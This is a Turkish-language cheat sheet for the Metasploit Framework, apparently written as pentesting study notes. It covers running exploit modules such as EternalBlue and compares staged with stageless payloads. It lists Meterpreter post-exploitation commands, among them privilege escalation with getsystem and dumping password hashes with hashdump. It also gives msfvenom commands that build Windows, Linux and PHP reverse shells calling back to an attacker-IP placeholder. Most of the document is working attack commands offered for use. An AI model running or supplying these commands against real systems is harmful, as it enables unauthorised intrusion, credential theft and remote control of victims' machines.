# 💣 Metasploit Framework Kullanımı

**Amaç:** Zafiyet taraması, hazır exploit modüllerini çalıştırma, payload üretme ve hedef sistemde oturum (Meterpreter) yönetme işlemlerini tek bir çatı altından yürütmek.

---

## 1. Temel Konsol Komutları (`msfconsole`)

```bash
# Veritabanını başlatma ve Metasploit'i hızlı (bannersız) açma
sudo systemctl start postgresql
msfconsole -q
```

### Konsol İçi Hızlı Akış
```text
msf6 > search eternalblue              # Zafiyet veya servis adı ara
msf6 > use 0                           # Listeden 0 numaralı modülü seç
msf6 > show options                    # Zorunlu (Required: yes) ayarları gör
msf6 > set RHOSTS <HEDEF_IP>           # Hedef IP adresini tanımla
msf6 > set LHOST tun0                  # Kendi VPN/Ağ arayüzünü tanımla
msf6 > set LPORT 4444                  # Dinlenecek portu belirle
msf6 > check                           # Saldırmadan önce hedefin zafiyetli olup olmadığını test et
msf6 > exploit (veya run)              # Saldırıyı başlat
```

---

## 2. Payload Türleri: Staged vs Stageless

* **Staged (`windows/x64/meterpreter/reverse_tcp`):** Küçük bir başlatıcı (stager) gönderir; bağlantı kurulunca payload'ın geri kalanını ağ üzerinden çeker. Boyutu küçüktür ama IDS/Antivirüs tarafından daha kolay yakalanır.
* **Stageless (`windows/x64/meterpreter_reverse_tcp`):** Tüm payload tek parça halindedir (`_` alt çizgi ile ayrılır). Daha kararlıdır ve kısıtlı ortamlarda daha iyi çalışır.

---

## 3. Meterpreter Temel Komutları

Hedef sistemde `meterpreter >` oturumu açıldığında kullanılan en kritik komutlar:

| Komut | İşlevi |
| :--- | :--- |
| `sysinfo` | Hedef makinenin işletim sistemi, mimarisi ve bilgisayar adını gösterir. |
| `getuid` | Şu an sistemde hangi kullanıcı yetkisiyle bulunduğunu gösterir. |
| `getsystem` | Bilinen yerel tekniklerle otomatik olarak `NT AUTHORITY\SYSTEM` yetkisine çıkmayı dener. |
| `hashdump` | Windows SAM veritabanındaki kullanıcı parola hash'lerini döker (SYSTEM yetkisi gerekir). |
| `ps` / `migrate <PID>` | Çalışan süreçleri listeler ve oturumu daha kararlı bir sürece (örn: `explorer.exe`) taşır. |
| `upload` / `download` | Hedef makineye dosya yükler veya hedeften kendi makinene dosya indirir. |
| `shell` | Standart Windows CMD veya Linux Bash kabuğuna düşer (`exit` ile Meterpreter'a dönülür). |
| `background` (`Ctrl+Z`) | Mevcut oturumu kapatmadan arka plana atar (`sessions -i 1` ile geri dönülür). |

---

## 4. Msfvenom ile Bağımsız Payload Üretme

Metasploit dışındaki (örneğin File Upload veya manuel RCE) zafiyetlerde kullanmak üzere zararlı dosya üretme aracıdır:

```bash
# Windows Reverse Shell (.exe)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<SALDIRGAN_IP> LPORT=4444 -f exe -o shell.exe

# Linux Reverse Shell (.elf)
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<SALDIRGAN_IP> LPORT=4444 -f elf -o shell.elf

# PHP Web Shell (.php)
msfvenom -p php/meterpreter_reverse_tcp LHOST=<SALDIRGAN_IP> LPORT=4444 -f raw -o shell.php
```